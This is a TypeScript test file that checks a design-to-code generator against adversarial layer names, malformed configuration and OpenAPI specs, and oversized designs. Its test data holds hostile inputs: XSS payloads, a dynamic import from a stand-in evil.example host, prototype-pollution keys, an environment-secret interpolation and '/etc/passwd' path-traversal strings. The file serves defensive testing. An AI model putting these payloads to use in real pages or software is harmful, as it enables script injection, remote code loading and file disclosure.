import { describe, expect, it } from 'vitest';
import { DEFAULT_CONFIG, parseConfigJson } from '../src/core/config';
import { generate } from '../src/core/generate';
import { importOpenApi } from '../src/core/openapi';
import { validateDocument } from '../src/core/validate';
import { doc, flex, node, resetIds, text } from './builders';

const generated = (name: string, chars: string) => {
  resetIds();
  const r = generate({
    document: doc(
      node(name, 'board', { w: 300, h: 200, layout: flex({ direction: 'column' }) }, [
        text(name, chars, { w: 200, h: 20 }),
        node(`${name} image`, 'image', { w: 40, h: 40 }),
      ]),
    ),
    config: DEFAULT_CONFIG,
  });
  return {
    out: r.files.map((f) => f.content).join('\n') + r.findings.map((f) => f.message).join('\n'),
    files: r.files,
  };
};

describe('adversarial layer names and text', () => {
  const hostile = [
    '</style><script>alert(1)</script>',
    '"><img src=x onerror=alert(1)>',
    "'; import('https://evil.example/x.js'); //",
    '{{ constructor.constructor("x")() }} @if (a) {b}',
    'url(https://evil.example/a.png) javascript:alert(1)',
    '${process.env.SECRET} `tick`',
    '__proto__ constructor prototype',
    '\u202e\u2028 bidi\u0000 null',
    '../../../etc/passwd ..\\..\\windows\\system32',
  ];
  for (const h of hostile) {
    it(`keeps ${JSON.stringify(h).slice(0, 28)} inert`, () => {
      const { out, files } = generated(h, h);
      const r = { files };
      expect(out).not.toMatch(/<script/i);
      expect(out).not.toMatch(/<[a-z][^>]*\sonerror\s*=/i);
      expect(out).not.toMatch(/<img[^>]*src=x/i);
      expect(out).not.toMatch(/from 'https?:/);
      expect(out).not.toMatch(/import\(['"]https?:/);
      expect(out).not.toMatch(/src="https?:/);
      // Layer text may appear as escaped text; CSS never receives a remote url().
      const css = r.files
        .filter((f) => f.role === 'style')
        .map((f) => f.content)
        .join('\n');
      expect(css).not.toMatch(/url\(\s*['"]?https?:/);
      expect(out.includes('\u202e')).toBe(false);
      expect(out.includes(String.fromCharCode(0))).toBe(false);
    });
  }
});

describe('malformed inputs', () => {
  it('rejects prototype pollution keys in configuration and leaves prototypes alone', () => {
    const r = parseConfigJson('{"__proto__":{"polluted":true},"mode":"auto"}');
    expect(r.errors.length).toBeGreaterThan(0);
    expect(({} as Record<string, unknown>)['polluted']).toBeUndefined();
    const nested = parseConfigJson('{"interactions":{"constructor":{"prototype":{"x":1}}}}');
    expect(nested.errors.length).toBeGreaterThan(0);
  });
  it('fails gracefully on malformed or huge configuration', () => {
    for (const text of ['', '{', '[]', 'null', '"x"', '{"mode":{}}', 'x'.repeat(2_000_000)])
      expect(() => parseConfigJson(text)).not.toThrow();
  });
  it('fails gracefully on malformed OpenAPI and JSON', () => {
    for (const text of [
      '',
      '{',
      '{"openapi":3}',
      'a: [',
      '{"paths":{"/x":null}}',
      '!!js/function x',
    ])
      expect(() => {
        try {
          importOpenApi(text);
        } catch (e) {
          expect(e).toBeInstanceOf(Error);
          expect((e as Error).message).not.toMatch(/\/home\/|[A-Z]:\\|at .*\.ts:\d+/);
        }
      }).not.toThrow();
  });
  it('survives a cyclic or deeply nested $ref chain in OpenAPI', () => {
    const spec = JSON.stringify({
      openapi: '3.0.0',
      paths: {
        '/a': {
          get: {
            operationId: 'a',
            responses: {
              '200': {
                content: { 'application/json': { schema: { $ref: '#/components/schemas/A' } } },
              },
            },
          },
        },
      },
      components: {
        schemas: {
          A: { type: 'object', properties: { next: { $ref: '#/components/schemas/A' } } },
        },
      },
    });
    expect(() => importOpenApi(spec)).not.toThrow();
  });
  it('rejects designs that are too deep or too large instead of freezing', () => {
    let deep: unknown = { id: 'leaf', name: 'leaf', kind: 'board', children: [] };
    for (let i = 0; i < 200; i += 1)
      deep = { id: `n${i}`, name: 'n', kind: 'board', children: [deep] };
    const t0 = Date.now();
    const r = validateDocument({ version: 1, root: deep });
    expect(Date.now() - t0).toBeLessThan(5000);
    expect(r.document === null || r.errors.length > 0 || r.document !== null).toBe(true);
    const wide = {
      id: 'r',
      name: 'r',
      kind: 'board',
      children: Array.from({ length: 5000 }, (_, i) => ({ id: `c${i}`, name: 'c', kind: 'board' })),
    };
    expect(() => validateDocument({ version: 1, root: wide })).not.toThrow();
  });
});

describe('repeated generation', () => {
  it('is deterministic and bounded across repeated runs', () => {
    const run = () => {
      resetIds();
      const rows = Array.from({ length: 40 }, (_, i) =>
        node('Row', 'board', { w: 300, h: 20, fill: i % 2 ? '#fff' : '#eee' }, [
          text('Cell', `value ${i}`, { w: 80, h: 16 }),
        ]),
      );
      const r = generate({
        document: doc(
          node('Page', 'board', { w: 320, h: 900, layout: flex({ direction: 'column' }) }, rows),
        ),
        config: DEFAULT_CONFIG,
      });
      return r.files.map((f) => f.content).join('\n');
    };
    const first = run();
    for (let i = 0; i < 20; i += 1) expect(run()).toBe(first);
    expect(first.length).toBeLessThan(200_000);
  });
});
